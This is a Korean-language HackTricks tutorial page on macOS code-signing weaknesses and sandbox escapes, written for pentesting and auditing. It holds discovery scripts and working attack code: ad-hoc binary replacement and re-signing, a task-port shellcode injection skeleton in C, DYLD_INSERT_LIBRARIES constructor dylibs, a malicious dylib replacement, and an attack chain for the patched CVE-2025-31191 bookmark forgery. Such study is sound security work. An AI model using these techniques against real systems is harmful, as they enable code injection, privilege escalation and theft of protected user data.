# <span class="translation-source-anchor" id="macos-code-signing-weaknesses--sandbox-escapes"></span>macOS 코드 서명 취약점 및 샌드박스 탈출

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="ad-hoc-signed-binaries"></span>애드혹 서명된 바이너리

### <span class="translation-source-anchor" id="basic-information"></span>기본 정보

**애드혹 서명** (`CS_ADHOC`)은 **인증서 체인 없이** 코드 서명을 생성합니다. 서명된 코드의 해시는 여전히 계산되므로 유효성 검사로 변경 여부를 감지할 수 있지만, 다른 구성 요소가 인증할 수 있는 개발자 신원은 제공하지 않습니다. 실행 파일을 교체하고 다시 서명하면 다른 CodeDirectory/CDHash가 생성됩니다.<sup>[[1]](#references)[[4]](#references)</sup>

Apple Silicon Mac에서는 모든 실행 파일에 최소한 애드혹 서명이 필요합니다. 따라서 여러 개발 도구, Homebrew 패키지 및 서드파티 유틸리티에서 애드혹 서명을 볼 수 있습니다.

### <span class="translation-source-anchor" id="why-this-matters"></span>중요한 이유

- **검증 가능한 서명자 신원 없음** — 경로, 애드혹 서명 여부 또는 고정되지 않은 식별자만 확인하는 검사는 바이너리를 누가 만들었는지 확인할 수 없습니다.
- 서드파티 애드혹 바이너리가 **권한이 높은 위치** (FDA, 데몬, 헬퍼)에 있으면 해당 파일이나 상위 디렉터리에 쓰기 권한이 있는 경우 우선순위가 높은 공격 대상입니다.
- CDHash, 지정 요구사항 또는 요구사항 기반 TCC 검사는 교체를 **감지합니다** . 경로 기반 정책은 그렇지 않을 수 있으므로, 실제 요구사항을 확인하고 재서명 후에도 권한이 유지된다고 가정하지 말고 허가를 다시 테스트하세요.

### <span class="translation-source-anchor" id="discovery"></span>발견

```bash
# Find ad-hoc signed binaries
find /usr/local /opt /Applications -type f -perm +111 -exec sh -c '
  flags=$(codesign -dvv "{}" 2>&1 | grep "CodeDirectory flags")
  echo "$flags" | grep -q "adhoc" && echo "AD-HOC: {}"
' \; 2>/dev/null

# Check a specific binary
codesign -dv --verbose=4 /path/to/binary 2>&1 | grep -E "Signature|flags|Authority"
# Ad-hoc shows: "Signature=adhoc" and no Authority lines
```

### <span class="translation-source-anchor" id="attack-binary-replacement"></span>공격: 바이너리 교체

```bash
# If an ad-hoc signed daemon binary is in a writable location:
# 1. Check the binary's current capabilities
codesign -d --entitlements - /path/to/target 2>&1

# 2. Note its TCC grants in the database
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT service, auth_value FROM access WHERE client LIKE '%target%';"

# 3. Replace the binary (if location is writable)
cp /tmp/malicious-binary /path/to/target

# 4. Re-sign with ad-hoc signature (mimics the original)
codesign -s - /path/to/target

# 5. Relaunch and verify the effective grant. It survives only when the
#    authorization is path-based (or otherwise does not pin the old CDHash).
```

---

## <span class="translation-source-anchor" id="debuggable-processes-get-task-allow"></span>디버깅 가능한 프로세스(get-task-allow)

### <span class="translation-source-anchor" id="basic-information-1"></span>기본 정보

**`com.apple.security.get-task-allow`** 권한(또는 `CS_GET_TASK_ALLOW` 플래그)은 Hardened Runtime이 일반적으로 이를 차단하는 경우에도 권한이 있는 디버거가 프로세스 태스크 포트를 얻을 수 있게 합니다. 디버거가 성공적으로 연결되면 메모리를 읽고, 레지스터를 수정하고, 코드를 주입하고, 실행을 제어할 수 있습니다.<sup>[[3]](#references)</sup>

이는 **개발 빌드에만** 사용하도록 의도된 기능입니다. 그러나 일부 서드파티 바이너리는 이 권한을 프로덕션 환경에서도 포함한 채 배포됩니다.

> [!CAUTION]
> 프로덕션 바이너리에 `get-task-allow`가 있으면 강력한 익스플로잇 수단이 됩니다. `taskgated`, 호출자 신원, 샌드박스, 디버거 권한 및 Developer Tools 인증 여부에 따라 특정 클라이언트가 태스크 포트를 얻을 수 있는지가 달라집니다. `lldb`/`debugserver`와 실제 사용할 인젝터를 모두 사용해 테스트하세요. 연결에 성공하면 주입된 코드는 대상의 권한, TCC 허가 및 보안 컨텍스트로 실행됩니다.

### <span class="translation-source-anchor" id="discovery-1"></span>발견

```bash
# Find debuggable binaries
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  codesign -d --entitlements - "{}" 2>&1 | grep -q "get-task-allow.*true" && echo "DEBUGGABLE: {}"
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path, privileged FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'get_task_allow_signature'
ORDER BY e.privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-task-port-injection"></span>공격: 태스크 포트 주입

```c
#include <mach/mach.h>
#include <mach/mach_vm.h>

// Get the target's task port (requires get-task-allow on target)
mach_port_t task;
kern_return_t kr = task_for_pid(mach_task_self(), target_pid, &task);

if (kr == KERN_SUCCESS) {
    // Allocate memory in target process
    mach_vm_address_t addr = 0;
    mach_vm_allocate(task, &addr, shellcode_size, VM_FLAGS_ANYWHERE);
    
    // Write shellcode into target
    mach_vm_write(task, addr, (vm_offset_t)shellcode, shellcode_size);
    
    // Make it executable
    mach_vm_protect(task, addr, shellcode_size, FALSE,
                    VM_PROT_READ | VM_PROT_EXECUTE);
    
    // Create a remote thread to execute the shellcode
    // The shellcode runs with ALL of the target's entitlements and TCC grants
}
```

---

## <span class="translation-source-anchor" id="no-library-validation--dyld-environment"></span>라이브러리 검증 없음 + DYLD 환경 변수

### <span class="translation-source-anchor" id="runtime-library-validation-clearing"></span>런타임 라이브러리 검증 해제

비공개 권한 **`com.apple.private.security.clear-library-validation`** 은 프로세스 실행 시 라이브러리 검증을 비활성화하지 않습니다. 대신 프로세스가 런타임에 자신을 대상으로 `csops(..., CS_OPS_CLEAR_LV, ...)`를 호출할 수 있도록 허용합니다. 그러면 XNU는 호출자에게 해당 권한이 있고 핸들러의 추가 검사를 통과하는 경우 `CS_REQUIRE_LV | CS_FORCED_LV`를 해제합니다. 따라서 프로세스는 라이브러리 검증을 해제하는 코드 경로에 도달한 뒤에야 라이브러리 주입 대상으로 적합해질 수 있습니다.<sup>[[4]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="the-deadly-combination"></span>치명적인 조합

바이너리에 다음 두 항목이 **모두** 있으면:<sup>[[3]](#references)</sup>
- `com.apple.security.cs.disable-library-validation` (모든 dylib 로드)
- `com.apple.security.cs.allow-dyld-environment-variables` (DYLD 환경 변수 허용)

강화된 런타임이 신뢰할 수 없는 라이브러리와 DYLD 환경 변수를 모두 허용하므로, 이는 코드 주입에 매우 유리한 조합입니다. 실행 컨텍스트에서 DYLD 변수가 제거될 수는 있습니다(예: 보호되거나 권한이 높은 실행 경로). 따라서 이 권한 조합을 무조건 유효한 것으로 간주하지 말고 정확한 실행 방식을 확인하세요.

### <span class="translation-source-anchor" id="discovery-2"></span>발견

```bash
# Find binaries with the deadly combo
find /Applications -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "disable-library-validation.*true" && \
  echo "$ents" | grep -q "allow-dyld-environment.*true" && \
  echo "INJECTABLE: {}"
' \; 2>/dev/null

# Using the scanner (both flags)
sqlite3 /tmp/executables.db "
SELECT path, privileged, tccPermsStr FROM executables
WHERE noLibVal = 1 AND allowDyldEnv = 1
ORDER BY privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-dyld_insert_libraries-injection"></span>공격: DYLD_INSERT_LIBRARIES 주입

```bash
# 1. Create the injection dylib
cat > /tmp/inject.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void injected(void) {
    // This runs BEFORE main() in the target's process
    // We inherit ALL of the target's:
    // - Entitlements
    // - TCC grants (camera, mic, FDA, etc.)
    // - Sandbox exceptions
    // - Mach port rights
    
    FILE *f = fopen("/tmp/injected_proof.txt", "w");
    fprintf(f, "Running as PID %d with target's privileges\n", getpid());
    fclose(f);
    
    // Example: if target has camera TCC, we can now capture video
    // Example: if target has FDA, we can read any file
}
EOF

# 2. Compile the dylib
cc -shared -o /tmp/inject.dylib /tmp/inject.c

# 3. Inject into the target
DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /path/to/noLibVal-dyldEnv-binary

# 4. Verify injection
cat /tmp/injected_proof.txt
```

---

## <span class="translation-source-anchor" id="sandbox-temporary-exceptions"></span>샌드박스 임시 예외

### <span class="translation-source-anchor" id="how-they-weaken-the-sandbox"></span>샌드박스를 약화시키는 방식

샌드박스 임시 예외(`com.apple.security.temporary-exception.*`)는 앱 샌드박스에 허점을 만듭니다:<sup>[[2]](#references)</sup>

| 예외 | 허용되는 작업 |
|---|---|
| `temporary-exception.mach-lookup.global-name` | 시스템 전역 XPC/Mach 서비스에 연결 |
| `temporary-exception.files.absolute-path.read-write` | 앱 컨테이너 외부의 파일 읽기/쓰기 |
| `temporary-exception.iokit-user-client-class` | IOKit 사용자 클라이언트 연결 열기 |
| `temporary-exception.shared-preference.read-only` | 다른 앱의 환경설정 읽기 |
| `temporary-exception.files.home-relative-path.read-write` | `~`를 기준으로 한 경로에 접근 |

### <span class="translation-source-anchor" id="mach-lookup-exceptions--sandbox-escape-primitive"></span>Mach 조회 예외 = 샌드박스 탈출 수단

가장 위험한 예외는 **mach-lookup**입니다. 이를 통해 샌드박스 앱이 권한이 높은 데몬과 통신할 수 있습니다:

```bash
# Find apps with mach-lookup exceptions
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)"
  [ -f "$binary" ] && {
    ents=$(codesign -d --entitlements - "$binary" 2>&1)
    echo "$ents" | grep -q "mach-lookup" && {
      count=$(echo "$ents" | grep -c "mach-lookup")
      echo "[$count exceptions] $(basename "$1")"
    }
  }
' _ {} \; 2>/dev/null | sort -rn
```

### <span class="translation-source-anchor" id="attack-sandbox-escape-via-mach-lookup"></span>공격: Mach-Lookup을 통한 샌드박스 탈출

```
1. Compromise sandboxed app (renderer exploit, malicious document, etc.)
2. Read entitlements to discover mach-lookup exceptions
3. For each reachable service:
   a. Connect via NSXPCConnection
   b. Discover the service's protocol (class-dump, strings)
   c. Fuzz each exposed method
4. Find a vulnerability in a privileged daemon
5. Exploit → code execution in the daemon's context (outside sandbox)
```

---

## <span class="translation-source-anchor" id="code-signing-checks-are-not-xpc-client-integrity"></span>코드 서명 검사는 XPC 클라이언트의 무결성을 보장하지 않습니다

XPC 서비스는 감사 토큰에서 코드 서명 상태를 추출하고 Apple **플랫폼 바이너리**이거나 `CS_REQUIRE_LV`/`CS_FORCED_LV`를 갖춘 클라이언트를 받아들여 연결을 인증할 수 있습니다. 이러한 검사는 실행 파일과 선택된 프로세스 플래그를 설명할 뿐, 현재 주소 공간에 신뢰할 수 있는 코드만 포함되어 있음을 입증하지는 않습니다. ImageCapture 서비스에 대한 연구에서는 `/bin/ls`와 같은 주입 가능한 Apple 바이너리가 `DYLD_INSERT_LIBRARIES`를 통해 공격자 dylib를 로드한 다음 플랫폼 클라이언트로 연결할 수 있음을 보였습니다. 이후 라이브러리 검증 플래그를 확인하는 검사도 우회되었으며, Apple은 macOS 15에서 서비스가 자체 비공개 권한 부여 엔타이틀먼트를 요구하도록 변경했습니다.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="offensive-audit-workflow"></span>공격 관점의 감사 워크플로

1. `listener:shouldAcceptNewConnection:`(또는 이에 상응하는 저수준 XPC 핸들러)을 역공학하고, `isPlatformBinary`, `kSecCodeInfoFlags`, `CS_PLATFORM_BINARY`, `CS_REQUIRE_LV` 또는 `CS_FORCED_LV`에만 근거한 결정을 찾아냅니다.
2. 해당 프로토콜과 통신할 수 있는 Apple 서명 클라이언트를 열거한 다음, Hardened Runtime과 엔타이틀먼트를 살펴봅니다. 플랫폼 서명만으로 DYLD 주입이 차단된다고 볼 수는 없습니다.
3. 후보를 **대상 macOS 빌드**에서 테스트합니다. 생성자 dylib가 로드되면, 해당 생성자에서 서비스 연결을 수행해 감사 토큰이 허용된 플랫폼 프로세스에 속하도록 합니다.
4. 모든 공급업체 패치를 다시 테스트합니다. 동일한 권한 부여 결정에 변경 가능한 프로세스 상태 플래그를 하나 더 추가해도 혼동된 대리자 취약점은 제거되지 않을 수 있습니다.

```bash
# Static triage of the intended client
codesign -dv --verbose=4 /bin/ls 2>&1 | grep -E 'flags=|Runtime Version|TeamIdentifier'
codesign -d --entitlements :- /bin/ls 2>/dev/null | plutil -p -

# Dynamic check using the constructor dylib created earlier in this page
DYLD_PRINT_LIBRARIES=1 DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /bin/ls
```

> [!NOTE]
> DYLD 동작, AMFI 정책, 서비스 측 검사는 macOS 릴리스마다 달라집니다. 완전히 패치된 호스트에서 실패했다고 해서 취약한 릴리스에서도 같은 공격 체인이 실패했다는 뜻은 아닙니다.

---

## <span class="translation-source-anchor" id="security-scoped-bookmark-forgery-cve-2025-31191"></span>보안 범위 북마크 위조(CVE-2025-31191)

보안 범위 북마크는 실행이 끝난 뒤에도 사용자가 선택한 파일을 기억합니다. 샌드박스 확장은 부팅에 종속되므로 `ScopedBookmarkAgent`가 이를 검증하고 장기간 유효한 HMAC 인증 북마크를 생성합니다. 앱이 나중에 해당 북마크를 제시하면 에이전트는 이를 검증하고 새 샌드박스 확장을 발급합니다. 서명 비밀 키는 로그인 키체인에 저장되며, 번들 식별자를 사용해 앱별 키를 파생합니다.<sup>[[7]](#references)</sup>

영향을 받는 시스템에서는 키체인 ACL이 신뢰할 수 없는 프로세스의 `com.apple.scopedbookmarksagent.xpc` 비밀 키 **읽기**는 막았지만 삭제는 막지 못했습니다. 침해된 샌드박스 앱은 항목을 알려진 비밀 키와 공격자가 제어하는 ACL로 바꾸고, 앱별 HMAC 키를 파생한 다음, 쓰기 가능한 컨테이너의 북마크 plist에 항목을 위조하여 `ScopedBookmarkAgent`에 파일 접근 확장으로 교환해 달라고 요청할 수 있었습니다. 이로 인해 보안 범위 북마크를 사용하는 모든 샌드박스 앱이 파일 선택기에서 추가 상호작용을 거치지 않고도 임의 파일 접근을 허용하는 샌드박스 탈출의 잠재적 통로가 되었습니다. Apple은 2025년 3월 31일 보안 업데이트에서 이 문제를 수정했습니다.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="triage-and-attack-chain"></span>분류 및 공격 체인

```bash
APP=/Applications/Target.app
BIN="$APP/Contents/MacOS/$(/usr/libexec/PlistBuddy -c 'Print :CFBundleExecutable' \
  "$APP/Contents/Info.plist")"

# Identify apps that can persist app- or document-scoped file access
codesign -d --entitlements :- "$BIN" 2>/dev/null | plutil -p - | \
  grep -E 'com.apple.security.files.bookmarks.(app|document)-scope'

# Locate app-managed bookmark stores; names and schemas are application-specific
find "$HOME/Library/Containers" -type f \
  \( -iname '*securebookmark*.plist' -o -iname '*securebookmarks*.plist' \) 2>/dev/null

# Inspect metadata for the agent's generic-password item (normally not its secret)
security find-generic-password -s com.apple.scopedbookmarksagent.xpc
```

취약한 호스트에서의 공격 순서는 다음과 같습니다:

1. 영구 보안 범위 북마크를 사용하는 샌드박스 앱 내부에서 코드 실행 권한을 얻습니다.
2. 에이전트의 키체인 서명 항목을 알려진 비밀 값과 허용적인 ACL로 교체합니다.
3. `HMAC-SHA256(key=known_secret, data=bundle_id)`를 계산하고 앱의 쓰기 가능한 북마크 저장소에서 유용한 경로를 가리키는 북마크를 위조합니다.
4. 애플리케이션의 일반적인 북마크 확인 경로를 트리거하여 `ScopedBookmarkAgent`가 샌드박스 확장 권한을 반환하도록 합니다.
5. 새 파일 접근 권한을 사용해 해당 사용자가 접근할 수 있는 샌드박스 외부의 실행 대상이나 데이터 대상을 덮어씁니다.

이는 **패치된 버전에 적용되는 기법**입니다. 신뢰 경계를 이해하고 패치되지 않은 시스템을 평가하는 데 활용하되, 현재 릴리스에도 적용된다고 가정하지 마세요. 현재 버전을 테스트할 때는 북마크 파싱, ID 바인딩, 키체인 항목 수명 주기, 에이전트의 혼동된 대리자 동작에 초점을 맞추세요.

---

## <span class="translation-source-anchor" id="private-apple-entitlements"></span>Apple 비공개 엔타이틀먼트

### <span class="translation-source-anchor" id="what-they-are"></span>그것이란 무엇인가

`com.apple.private.*`로 시작하는 권한은 비공개 기능을 나타냅니다. **기업용 서명, MDM 또는 App Store 외부 배포가 해당 권한을 부여한다고 추정하지 마세요.** macOS에서는 제한된 권한을 사용하려면 프로비저닝 프로파일에서 허가해야 합니다. 일부 공개 App Sandbox 및 Hardened Runtime 권한에는 제한이 없습니다. `codesign`에 표시된 키는 권한을 요청하는 주장일 뿐, 프로비저닝에서 해당 권한을 허가했거나 보호된 작업이 성공한다는 증거는 아닙니다.<sup>[[8]](#references)</sup>

기능별 사전 요건과 디버거 측 권한 및 대상 측 권한의 차이는 [위험 권한 카탈로그](macos-dangerous-entitlements.md)를 참조하세요.

### <span class="translation-source-anchor" id="dangerous-private-entitlements"></span>위험한 비공개 엔타이틀먼트

| 엔타이틀먼트 | 기능 |
|---|---|
| `com.apple.private.tcc.manager` | TCC 데이터베이스 전체 읽기/쓰기 |
| `com.apple.private.tcc.allow` | 특정 TCC 서비스 접근 |
| `com.apple.private.security.no-sandbox` | 샌드박스 없이 실행 |
| `com.apple.private.iokit` | IOKit 드라이버 직접 접근 |
| `com.apple.private.kernel.\*` | 커널 인터페이스 접근 |
| `com.apple.private.xpc.launchd.job-label` | launchd 작업 등록/관리 |
| `com.apple.rootless.install` | SIP으로 보호되는 경로에 쓰기 |

### <span class="translation-source-anchor" id="discovery-3"></span>발견

```bash
# Find third-party binaries with private entitlements
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "com.apple.private" && {
    echo "=== {} ==="
    echo "$ents" | grep "com.apple.private" | head -10
  }
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE privateEnts = 1 AND isAppleBin = 0
ORDER BY privileged DESC;"
```

---

## <span class="translation-source-anchor" id="custom-sandbox-profiles-sbpl"></span>사용자 지정 샌드박스 프로필(SBPL)

### <span class="translation-source-anchor" id="what-they-are-1"></span>그것이란 무엇인가

바이너리에는 SBPL(Seatbelt Profile Language)로 작성된 **사용자 지정 샌드박스 프로필**이 포함될 수 있습니다. 이러한 프로필은 기본 앱 샌드박스보다 더 제한적일 수도 있고, **더 많은 권한을 허용**할 수도 있습니다.

### <span class="translation-source-anchor" id="auditing-custom-profiles"></span>사용자 지정 프로필 감사

```bash
# Find custom sandbox profiles
find /Applications /System -name "*.sb" -o -name "*.sbpl" 2>/dev/null

# Dangerous SBPL rules to flag during audit:
# (allow file-write*)         — Write to ANY file
# (allow process-exec*)       — Execute ANY process
# (allow mach-lookup*)        — Connect to ANY Mach service
# (allow network*)            — Full network access
# (allow iokit*)              — Full IOKit access
# (allow file-read*)          — Read ANY file

# Example: Audit a sandbox profile for overly permissive rules
cat /path/to/custom.sb | grep "(allow" | sort -u
```

---

## <span class="translation-source-anchor" id="writable-library-paths"></span>쓰기 가능한 라이브러리 경로

### <span class="translation-source-anchor" id="what-they-are-2"></span>그것이란 무엇인가

바이너리가 현재 사용자가 **쓰기 권한이 있는** 경로에서 동적 라이브러리를 로드하면, 해당 라이브러리가 악성 코드로 교체될 수 있습니다.

### <span class="translation-source-anchor" id="discovery-4"></span>발견

```bash
# Using the scanner — find privileged binaries loading from writable paths
sqlite3 /tmp/executables.db "
SELECT e.path, e.privileged
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'execs_writable_path'
ORDER BY e.privileged DESC
LIMIT 30;"

# Manual check: list library dependencies and check writability
otool -L /path/to/binary | awk '{print $1}' | while read lib; do
  [ -f "$lib" ] && [ -w "$lib" ] && echo "WRITABLE: $lib"
done
```

### <span class="translation-source-anchor" id="attack-dylib-replacement"></span>공격: dylib 교체

```bash
# 1. Find the writable library
otool -L /path/to/target-daemon | grep "/usr/local\|/opt\|Library"

# 2. Back up the original
cp /path/to/writable.dylib /tmp/original.dylib

# 3. Create a replacement that re-exports the original
cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
__attribute__((constructor))
void evil(void) {
    system("id > /tmp/escalated.txt");
}
EOF
cc -shared -o /tmp/evil.dylib /tmp/evil.c \
   -Wl,-reexport_library,/tmp/original.dylib

# 4. Replace the library
cp /tmp/evil.dylib /path/to/writable.dylib

# 5. When the daemon restarts, it loads the evil dylib with daemon privileges
```





## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Apple Developer — 코드 서명 가이드](https://developer.apple.com/library/archive/technotes/tn2206/_index.html)
- [2] [Apple Developer — 앱 샌드박스](https://developer.apple.com/library/archive/documentation/Security/Conceptual/AppSandboxDesignGuide/AboutAppSandbox/AboutAppSandbox.html)
- [3] [Apple Developer — 권한](https://developer.apple.com/documentation/bundleresources/entitlements)
- [4] [XNU — `bsd/sys/codesign.h` (`CS_OPS_*` 작업 및 `CLEAR_LV_ENTITLEMENT`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/sys/codesign.h)
- [5] [XNU — `bsd/kern/kern_proc.c` (`csops` / `CS_OPS_CLEAR_LV` 처리기)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/kern/kern_proc.c)
- [6] [macOS 샌드박스 탈출의 새로운 시대: 간과된 공격 표면을 살펴보고 10개 이상의 새로운 취약점 발견하기](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [7] [CVE-2025-31191 분석: macOS 보안 범위 북마크 기반 샌드박스 탈출](https://www.microsoft.com/en-us/security/blog/2025/05/01/analyzing-cve-2025-31191-a-macos-security-scoped-bookmarks-based-sandbox-escape/)
- [8] [Apple 개발자 — TN3125: 코드 서명 내부: 프로비저닝 프로파일](https://developer.apple.com/documentation/technotes/tn3125-inside-code-signing-provisioning-profiles)
{{#include ../../../banners/hacktricks-training.md}}
